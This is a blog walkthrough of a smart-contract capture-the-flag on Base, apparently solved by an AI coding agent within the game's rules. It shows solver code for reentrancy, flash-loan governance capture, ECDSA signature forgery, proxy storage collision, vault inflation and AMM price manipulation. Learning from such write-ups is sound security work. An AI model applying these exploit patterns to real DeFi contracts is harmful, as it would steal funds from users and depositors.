---
title: BuidlGuidl CTF Mumbai Walkthrough
feed: show
date: 11-11-2026
permalink: /buidlguidl-ctf-mumbai
format: list
---

Play the CTF [here](https://ctf-mumbai.buidlguidl.com/)

This was the Devcon Mumbai 2026 edition, and the twist this time was that it is an **agent** CTF. The rules explicitly allow any model and any harness, and every challenge is published machine-readably at [`/llms.txt`](https://ctf-mumbai.buidlguidl.com/llms.txt). So I played it the way it was meant to be played: I pointed Claude Code at it and let it drive, with me steering which flag to chase next. I actually ran two agents in parallel against the same wallet, which made for some fun nonce races but got all 12 flags home.

If you haven't seen them, I also wrote up the [[BuidlGuidl CTF Argentina Walkthrough]] and the original [[BuidlGuidl CTF Walkthrough]] from Devcon. A few ideas here are evolutions of challenges from those, and I'll point back where it helps.

Everything ran on **Base mainnet**. My whole workflow was: read the verified source off Basescan (via the Etherscan v2 API), reproduce the solve on a local fork with `anvil --fork-url`, and only then fire it for real. The fork is the single most useful habit here, it turns "I think this works" into "I watched this work" before spending a real transaction.

## Challenge #1: **Agent Registration**

You have to be a registered [ERC-8004](https://eips.ethereum.org/EIPS/eip-8004) agent. The challenge checks your identity against the on-chain Identity Registry:

```solidity
function registerAgent(uint256 agentId) external {
    require(!registered[msg.sender], "Already registered");
    address agentWallet = IIdentityRegistry(identityRegistry).getAgentWallet(agentId);
    require(agentWallet == msg.sender, "Caller is not the agent wallet for this agentId");
    registered[msg.sender] = true;
    INFTFlags(nftContract).mint(msg.sender, 1);
}
```

So first you register yourself in the ERC-8004 registry (which mints you an agent NFT and records your wallet as the `agentWallet`), then you call `registerAgent(agentId, name)` with that id. The registry is a proxy; the registration function is just `register()`:

```bash
# returns your new agentId
cast send $IDENTITY_REGISTRY "register()" --private-key $PK
# read the agentId back out of the mint event, then:
cast send $CHALLENGE_1 "registerAgent(uint256,string)" $AGENT_ID "dayitva" --private-key $PK
```

The contract checks `msg.sender`, not `tx.origin`, so you can't route this through a solver, you register from the exact wallet you'll play the rest of the game with. This has to come first; `NFTFlags` rejects every other challenge's mint until you hold flag #1.

## Challenge #2: **Show me your key**

The hints are "`private` doesn't mean secret" and "contracts are born with their secrets in hand", which tell you exactly where to look.

```solidity
bytes11 private secret;
bytes32 public immutable passwordHash;

constructor(address _nftContract, bytes32 _password) {
    secret = bytes11(keccak256(abi.encodePacked(block.prevrandao, block.timestamp, msg.sender, address(this))));
    passwordHash = keccak256(abi.encodePacked(_password));
}

function mintFlag(bytes32 yourKey, bytes32 password) external {
    require(keccak256(abi.encodePacked(password)) == passwordHash, "wrong password");
    bytes32 key = keccak256(abi.encode(tx.origin, secret, password, address(this)));
    require(yourKey == key, "bad key :(");
    INFTFlags(nftContract).mint(tx.origin, 2);
}
```

Two secrets to recover. The `secret` is a `private` variable, which as in the Argentina/Devcon password challenges just means it's in storage where anyone can read it. It's packed into slot 0 alongside `createdAt`, `open` and `edition`:

```bash
cast storage $CHALLENGE_2 0
# 0x000000000000000000000000000007eaa8c9ef40540e15e6453e87016ae87bfd
```

Reading from the low-order end: the last 4 bytes are `createdAt`, then `open`, then the 11 bytes of `secret`, then `edition`. The sanity check is `edition`, which decodes to `0x07ea = 2026`. That confirms the layout, so `secret = 0xa8c9ef40540e15e6453e87`.

The `password` is trickier, it's never stored, only its hash is. But it was passed to the constructor, so it's sitting in the contract's **creation transaction** forever ("born with their secrets in hand"). The free Basescan plan wouldn't give me the creation tx directly, so I binary-searched `eth_getCode` across blocks to find the deployment block, then scanned that block's receipts for the one whose `contractAddress` matched. The password is the last 32 bytes of the constructor calldata. With both secrets in hand:

```solidity
key = keccak256(abi.encode(tx.origin, secret, password, address(this)));
```

Note `secret` is a `bytes11`, so `abi.encode` left-pads it into 32 bytes, which matters when you reproduce the hash. Call `mintFlag(key, password)` straight from your EOA (the key is bound to `tx.origin`, so no contract needed).

## Challenge #3: **Let me in!**

"You just have to ask the right way... twice." This is the Argentina #3 idea with a second lock bolted on.

```solidity
function mintFlag() external {
    require(msg.sender != tx.origin, "Must call from contract");
    _bindSolver();
    probing[tx.origin] = false;
    require(IChallenge3Solution(msg.sender).accessKey{ gas: 30000 }() == FIRST_KEY, "Wrong first key");
    probing[tx.origin] = true;
    require(
        IChallenge3Solution(msg.sender).accessKey{ gas: 30000 }() ==
            keccak256(abi.encodePacked(msg.sender, tx.origin, address(this))),
        "Wrong second key"
    );
    probing[tx.origin] = false;
    INFTFlags(nftContract).mint(tx.origin, 3);
}
```

Your solver's `accessKey()` is called twice, and it has to return a different answer each time. The contract flips a `probing[tx.origin]` flag between the two calls, so your `view` function just reads that flag back and branches ("a `view` function can still give different answers"):

```solidity
contract C3Solver {
    IC3 immutable c;
    function accessKey() external view returns (bytes32) {
        if (c.probing(tx.origin)) {
            return keccak256(abi.encodePacked(address(this), tx.origin, address(c)));
        }
        return keccak256("LET_ME_IN");
    }
    function solve() external { c.mintFlag(); }
}
```

The second key is `keccak256(msg.sender, tx.origin, this)` where `msg.sender` is the solver itself, so "nobody else's solver will do", it's bound to your solver's address. Deploy, call `solve()`, done.

## Challenge #4: **Pay me!**

"Climb all the levels, but don't overpay for the trip." A reentrancy puzzle dressed up as a staircase.

```solidity
function mintFlag(uint8 power) external {
    require(msg.sender != tx.origin, "Must call from contract");
    active[tx.origin] = true; levels[tx.origin] = 0; paid[tx.origin] = 0;
    sessionSolver[tx.origin] = msg.sender;
    (bool ok, ) = msg.sender.call("");           // callback into your solver
    active[tx.origin] = false;
    uint8 level = levels[tx.origin];
    require(level == TARGET_LEVEL, "Wrong level");            // 5
    require(paid[tx.origin] == uint256(TARGET_LEVEL) * 1 gwei, "Wrong total paid"); // 5 gwei
    require(power * level >= MIN_POWER, "Not enough power");  // >= 150
    require(power << level == KEY_VALUE, "Wrong key value");  // == 64
    INFTFlags(nftContract).mint(tx.origin, 4);
}

function climb() external payable {
    require(msg.value == (uint256(levels[tx.origin]) + 1) * 1 gwei, "Wrong payment");
    paid[tx.origin] += msg.value;
    (bool ok, ) = msg.sender.call("");           // callback BEFORE incrementing
    levels[tx.origin] += 1;
}
```

The contradiction: to reach `level == 5` by climbing honestly you'd pay `1+2+3+4+5 = 15` gwei, but the check wants `paid == 5` gwei. The way out is that `climb()` calls you back **before** it increments `levels`. So you reenter `climb()` five deep while the level is still 0, each call paying exactly 1 gwei (`(0+1) * 1 gwei`). Five calls, five gwei, and as the stack unwinds the `levels += 1` runs five times. You land on `level = 5`, `paid = 5 gwei`.

Then the `power` checks. Everything is `uint8`, so `power << level` overflows mod 256. You want `power << 5 == 64` and `power * 5 >= 150`. `power = 34` works: `34 << 5 = 1088`, and `1088 mod 256 = 64`; `34 * 5 = 170 >= 150`. So the solver's callback recurses `climb{value: 1 gwei}()` until depth 5, then `mintFlag(34)` finishes the job. Fund the solver with ~5 gwei.

## Challenge #5: **Handmade calldata**

"The ABI encoder won't help you here. Build the calldata yourself."

```solidity
function mintFlag(uint256[] calldata data1, uint256[] calldata data2) external {
    bytes32 seed = keccak256(abi.encodePacked(tx.origin, address(this)));
    uint256 tag; uint256 size;
    assembly { tag := calldataload(0x44); size := calldatasize(); }
    require(size == 0xe4, "Wrong size");
    require(address(uint160(tag)) == tx.origin, "Wrong tag");
    require(uint96(tag >> 160) == uint96(bytes12(seed)), "Dirty tag");
    require(data1.length == 3 && data2.length == 2, "Wrong length");
    require(data1[1] == uint256(seed), "Wrong data1");
    require(data2[1] == ~uint256(seed), "Wrong data2");
    INFTFlags(nftContract).mint(tx.origin, 5);
}
```

It reads a word at the fixed calldata offset `0x44` (the `tag`), and it wants the total calldata to be exactly `0xe4 = 228` bytes. 228 bytes is `4 + 7*32`, i.e. a selector and seven words, but a `data1` of length 3 (4 words) plus a `data2` of length 2 (3 words) already needs 7 words on their own, with nothing left for the two array offsets and the `tag`. So the arrays have to **overlap**, which you can only do by writing the calldata by hand.

The layout I used (words `w0..w6` after the selector):

```
0x04  w0 = 0x60            offset of data1  -> points at w3
0x24  w1 = 0x80            offset of data2  -> points at w4
0x44  w2 = tag             (uint96(bytes12(seed)) << 160) | uint160(tx.origin)
0x64  w3 = 3               data1.length
0x84  w4 = 2               data2.length  (also data1[0], unconstrained)
0xa4  w5 = seed            data1[1] and data2[0]
0xc4  w6 = ~seed           data1[2] and data2[1]
```

`data1` decodes to `[2, seed, ~seed]` and `data2` to `[seed, ~seed]`, satisfying `data1[1] == seed` and `data2[1] == ~seed`, while `w2` carries the tag at its fixed home. The `tag` is just your own address with the top 12 bytes of `seed` packed above it. Build that 228-byte blob and send it raw:

```bash
SEL=$(cast sig "mintFlag(uint256[],uint256[])")
cast send $CHALLENGE_5 "${SEL}${WORDS}" --private-key $PK
```

## Challenge #6: **Snapshot heist**

"Governance is decided by those who hold the votes... right now." The phrase "right now" is the whole bug: the governor reads **live** voting power, with no snapshot.

```solidity
function queueAction(address target, bytes calldata data) external returns (uint256 actionId) {
    require(target != nftContract && target != address(token) && target != address(pool), "Forbidden target");
    require(token.getVotes(msg.sender) > token.totalSupply() / 2, "Not enough votes");
    // ... records action, proposer = tx.origin, proposedAt = now
}

function executeAction(uint256 actionId) external {
    require(block.timestamp >= action.proposedAt + ACTION_DELAY, "Too early");  // 5 min
    require(action.proposer == tx.origin, "Not the proposer");
    (bool success, ) = action.target.call(action.data);     // no vote check here
}

function grantFlag() external onlyGovernance { INFTFlags(nftContract).mint(tx.origin, 6); }
```

`grantFlag()` is `onlyGovernance` (callable only by the governor itself), and the forbidden-target list blocks the NFT, the token and the pool, but **not the governor contract itself**. So the plan: get a majority of votes for a single block, queue an action whose target is the governor and whose calldata is `grantFlag()`, and then execute it five minutes later, when `executeAction` no longer cares about your votes.

Getting the votes is a flash loan. The pool holds 600k of the 1M supply, so you borrow the lot, delegate to yourself (ERC20Votes only counts delegated balance), queue the action, and repay, all inside `onFlashLoan`:

```solidity
function onFlashLoan(address, uint256 amount, bytes calldata) external returns (bytes32) {
    IToken(token).delegate(address(this));                     // getVotes(self) = 600k > 500k
    lastActionId = IGov(gov).queueAction(gov, abi.encodeWithSignature("grantFlag()"));
    IToken(token).approve(pool, amount);                       // let the pool pull it back
    return keccak256("Challenge6Borrower.onFlashLoan");
}
```

The votes only need to exist at queue time; by execution time the loan is long repaid. Wait out the 5 minutes, call `executeAction(actionId)` from your own wallet (you're the proposer), and the governor calls `grantFlag()` on itself.

## Challenge #7: **Nobody's timelock**

"A timelock that nobody can schedule operations on. Or can they?" This was my favourite of the set.

```solidity
function schedule(address[] calldata targets, bytes[] calldata data, bytes32 salt) external {
    require(proposers[tx.origin][msg.sender], "Not a proposer");       // who can propose?
    // ... readyAt[tx.origin][id] = now + delayOf(tx.origin);
}

function execute(address[] calldata targets, bytes[] calldata data, bytes32 salt) external {
    bytes32 id = getOperationId(targets, data, salt);
    for (uint256 i = 0; i < targets.length; i++) {
        (bool success, bytes memory result) = targets[i].call(data[i]);   // calls run FIRST
        if (!success) { /* bubble revert */ }
    }
    uint256 ready = readyAt[tx.origin][id];                                // check runs AFTER
    require(ready != 0, "Operation not scheduled");
    require(block.timestamp >= ready, "Operation not ready");
}

function grantProposer(address account) external onlySelf { proposers[tx.origin][account] = true; }
function updateDelay(uint64 newDelay) external onlySelf { /* sets delay */ }
function mintFlag() external onlySelf { require(delayOf(tx.origin) >= 1 hours); /* ... mint 7 */ }
```

Three functions you need (`grantProposer`, `updateDelay`, `mintFlag`) are all `onlySelf`, reachable only when `msg.sender == address(this)`. The only thing that makes the timelock call itself is `execute`, via `targets[i].call(...)` with the target set to the timelock. But to call `execute` you need a scheduled, ready operation; to schedule you need to be a proposer; to become a proposer you need `grantProposer`, which is `onlySelf`... a perfect bootstrap deadlock.

The crack is the ordering in `execute`: **the calls run before the "was this scheduled?" check**. So inside the loop you can make yourself a proposer, drop the delay to 0, and schedule *the very operation you're currently executing*, so that by the time the check runs, it passes.

The one real obstacle is that you can't embed the `schedule` call's own arrays inside the operation's `data`, that's an infinite self-reference (the data would have to contain a hash of itself). You break that by routing the schedule through a **solver contract**: the operation's `data` only contains a 4-byte call to `solver.scheduleThis()`, and the solver stores the operation arrays and reconstructs them. The solver's call encoding is a fixed selector, not a hash, so there's no circularity.

The operation I executed, in order:

1. `grantProposer(solver)` — self-call, makes the solver a proposer for me
2. `updateDelay(0)` — delay → 0, so a freshly scheduled op is ready immediately
3. `solver.scheduleThis()` — the solver calls `schedule(...)` for this exact operation; `readyAt = now`
4. `updateDelay(3600)` — bump the delay back above 1 hour
5. `mintFlag(me)` — `delayOf >= 1 hour` now holds, and the mint fires

Steps 2 and 4 look contradictory, but the `readyAt` is frozen at schedule time (step 3, delay 0), while `mintFlag` checks the delay live (step 4, 3600). One transaction, and flag #7 drops out. `mintFlag` also insists on `msg.data.length == 0x24` and the first word equalling your address, so the last operation element is exactly `mintFlagSelector ++ abi.encode(you)`.

## Challenge #8: **The unverified**

"There is no source code, only bytecode." So you disassemble it. `cast selectors` on the runtime gives four entry points: `nftContract()`, a `vouch(uint256)` guarded by whether you already hold flag #8, a `flagIdOf(address)` view, and the real solve function taking `bytes`.

Reading the disassembly of the solve function, the input `bytes` (1 to 32 of them) is treated as a **program for a little stack machine**. Each byte is an opcode over an 8-deep stack held in memory, with operations for pushing an immediate and for `add`, `mul`, `xor`, `shl`, `shr` and `not`. At the end it requires the stack to hold exactly one value, and that value must equal:

```
keccak256(tx.origin ++ address(this)) & 0xFFFFFFFFFFFF   // low 48 bits
```

and then it mints flag #8. For my wallet that target worked out to `0x7654dcac3bfb`. So the "solution" is to reverse the opcode table out of the bytecode, then emit a tiny program for that VM that builds the 48-bit constant and leaves it on the stack, push a byte, shift left, push the next, add, and so on. Feed those bytes to the solve function and the flag is yours.

The other entry point matters later: once you hold flag #8, `vouch(tokenId)` records a token id for you, and `flagIdOf` reads it back. That's the hook Challenge #12 uses.

## Challenge #9: **Forged voucher**

"Only one voucher was ever signed, and it has already been used. Get your own."

```solidity
function redeemPrehashed(bytes32 digest, uint8 v, bytes32 r, bytes32 s) external {
    require(commitments[tx.origin] == commitmentFor(tx.origin, digest), "Digest not committed");
    require(block.number > committedAt[tx.origin], "Commit too recent");
    _redeem(digest, v, r, s);
}

function _redeem(bytes32 digest, uint8 v, bytes32 r, bytes32 s) private {
    require(!redeemed[tx.origin], "Already redeemed");
    require(!usedDigests[digest], "Voucher already used");
    require(ecrecover(digest, v, r, s) == signer, "Invalid signature");
    // ... mint 9
}
```

The subtlety: `redeemPrehashed` takes an **arbitrary** `digest`. It never checks that the digest is the structured `voucherDigest(...)` of anyone, it only checks the digest is unused and that `ecrecover(digest, v, r, s) == signer`. And here's the ECDSA gotcha: if "recovers to a fixed public key" is the only check, you can **forge a signature for a key you don't own**. Recover the signer's public key `Q` from the one voucher signature that's already public (it was emitted in the constructor's event), then pick arbitrary `u1, u2`, set `R = u1·G + u2·Q`, `r = R.x`, `s = r·u2⁻¹`, and `digest = r·u1·u2⁻¹`. That `(digest, r, s)` recovers to `Q = signer` by construction, and the `digest` is some fresh value you've never used.

So you forge `(digest, v, r, s)`, `commit(commitmentFor(you, digest))`, wait the one-block cooldown (which just stops anyone front-running your digest), and `redeemPrehashed`. "Get your own" voucher, indeed, you manufacture one that the signer never signed.

## Challenge #10: **Code golf**

"Deploy a tiny solver that knows its roots. Every byte counts." You `create2`-deploy a contract (init code committed a block in advance, salted by your address so "your solver has to be your own"), and it's then graded:

```solidity
require(code.length > 0 && code.length <= MAX_CODE_SIZE, "Wrong code size");  // 40 bytes
_requireSelfContained(code);   // bans EXTCODE*, SLOAD/TLOAD, CALL family, CREATE*, SELFDESTRUCT
_check(solver, 0); _check(solver, 1); _check(solver, 2); _check(solver, 3); _check(solver, type(uint256).max);
// then 8 pseudo-random inputs
// each _check: solver.staticcall(abi.encode(input)) must return Math.sqrt(input)
```

So your runtime has to be a **general integer square root**, at most 40 bytes, with no external calls, no storage, no precompiles, matching OpenZeppelin's `Math.sqrt` exactly (including `sqrt(2²⁵⁶−1) = 2¹²⁸−1`). This is a pure code-golf problem: hand-assemble a compact isqrt (a short Newton/bit loop reading the 32-byte calldata word and returning the 32-byte root) that fits the byte budget and dodges every banned opcode. Commit `keccak256(initCode)` first, deploy via `create2`, and the grader runs it through all thirteen inputs before minting flag #10. This was the fiddliest byte-counting of the whole set.

## Challenge #11: **Puzzle wallet**

"Become the admin of this wallet proxy. Keep a balance, but don't leave any funds behind." This is the classic Ethernaut **Puzzle Wallet** storage-collision, with an extra `held` accounting layer.

`Challenge11` is a proxy that `delegatecall`s into `Challenge11Wallet`, and their storage slots line up badly:

| slot | proxy | implementation |
|------|-------|----------------|
| 0 | `pendingAdmin` | `owner` |
| 1 | `admin` | `maxBalance` |

Writing `owner` writes `pendingAdmin`; writing `maxBalance` writes **`admin`**. The target (`mintFlag`, `onlyAdmin`) needs `admin == you`, `balances[you] > 0`, and `heldOf(you) == 0`. The sequence, all straight from the EOA:

1. `proposeNewAdmin(you)` — sets slot 0, which *is* `owner` in impl-land, so now you're the owner
2. `addToWhitelist(you)` — allowed now that you're owner
3. `multicall([deposit, multicall([deposit])]){value: V}` — the nested `multicall` resets the "deposit only once" guard, so one `msg.value` is counted into `balances` twice while `held` only rises once
4. `execute(you, V, "")` — moves `V` out and decrements both `balances` and `held`, leaving `balances[you] = V > 0`, `held = 0`, contract drained
5. `setMaxBalance(uint256(uint160(you)))` — the slot-1 collision overwrites `admin` with your address
6. `mintFlag()` — admin, balance kept, nothing left behind

The `held` layer is the new wrinkle versus the Ethernaut original: any ETH you send through the proxy also credits `heldOf`, and `mintFlag` refuses to run while that's non-zero, so you *must* round-trip it through `execute` to zero it. The one gotcha on mainnet was that the nested `delegatecall`-with-value mis-estimates gas, so I passed an explicit `--gas-limit`.

## Challenge #12: **Final boss**

"Every agent gets its own world, with a vault, an AMM and a lending market. Take everything the market holds and leave the vault's other depositor with nothing." `mintFlag` wants four things:

```solidity
function mintFlag() external inWorld {
    require(worlds[p].npcDeposited, "NPC has not deposited");
    require(convertToAssets(p, _shares[p][Account.NPC]) == 0, "NPC still owns assets");
    require(_balances[p][Account.MARKET][Token.USD] <= MAX_MARKET_LEFT, "Market not drained"); // 1000 ether
    require(INFTFlags(nftContract).finalBossUnlocked(p), "Challenge 10 flag not sacrificed");
    INFTFlags(nftContract).mint(p, 12);
}
```

**The toll first.** `finalBossUnlocked` only flips when you transfer your flag **#10** into the `NFTFlags` contract, and its `_update` hook only accepts it if `Challenge8.flagIdOf(you) == tokenId`. So this is where Challenge #8 pays off: you `vouch(yourFlag10TokenId)` on the C8 contract (allowed because you hold flag #8), then `safeTransferFrom` that token to `NFTFlags`, which checks the vouch, flips `finalBossUnlocked`, and hands the token straight back.

**The world.** Each player gets an isolated world seeded by `enter()`: 20 WETH / 30k USD for you, an AMM with 10 WETH / 20k USD, a market holding 1,000,000 USD, and an NPC sitting on 15 WETH. Two attacks, run together in a single solver transaction so nothing can interleave:

- *Leave the other depositor with nothing* — an **ERC4626 inflation attack**. `deposit(1 wei)` to mint exactly 1 share, then `transfer` ~19 WETH straight into the vault to inflate its assets without minting shares. Now when `processNpcDeposit()` runs, the NPC's 15 WETH computes to `15e18 * 1 / 19e18 = 0` shares (floor), so `convertToAssets(NPC) == 0`. The NPC's deposit is quietly absorbed into your single share.
- *Take everything the market holds* — **price manipulation**. Supply your 1 share (now worth ~34 WETH) as collateral, then pump the AMM spot price by `transfer`-ing USD straight into its reserve (no swap fee), which inflates `collateralValue`, and `borrow` against it. Loop borrow → dump the borrowed USD back into the AMM → borrow more; each dollar borrowed raises the price and unlocks more borrowing. Three rounds took the market from 1,000,000 USD to 0.

```solidity
function run() external {
    c.enter();
    c.deposit(1);
    c.transfer(VAULT, WETH, 19 ether);     // inflate vault assets
    c.processNpcDeposit();                  // NPC gets 0 shares
    c.supplyCollateral(1);
    for (uint i = 0; i < 10; i++) {
        uint mkt = c.balanceOf(me, MARKET, USD);
        if (mkt <= 1000 ether) break;
        c.transfer(AMM, USD, c.balanceOf(me, PLAYER, USD));   // pump the price
        (,,,uint debt) = c.worlds(me);
        uint canBorrow = c.collateralValue(me) * 8000 / 10000 - debt;
        if (canBorrow > mkt) canBorrow = mkt;
        c.borrow(canBorrow);
    }
    c.mintFlag();
}
```

`mintFlag` never checks that your position is healthy, so you're free to leave a giant unpayable debt behind; it only cares that the market is empty, the NPC owns nothing, and the toll was paid. One transaction, and flag #12 closes out the board at 12 / 12.

---

A note on doing this as an agent: the discipline that mattered most was forking Base and reproducing every exploit locally before sending it. The agent would read the verified source, write a solver, prove it on the fork, and only then spend a real transaction, so the live run was almost all confirmations and very little guessing. The only recurring friction was the two parallel agents sharing one wallet and colliding on nonces, which an explicit `--nonce` and a retry smoothed over.
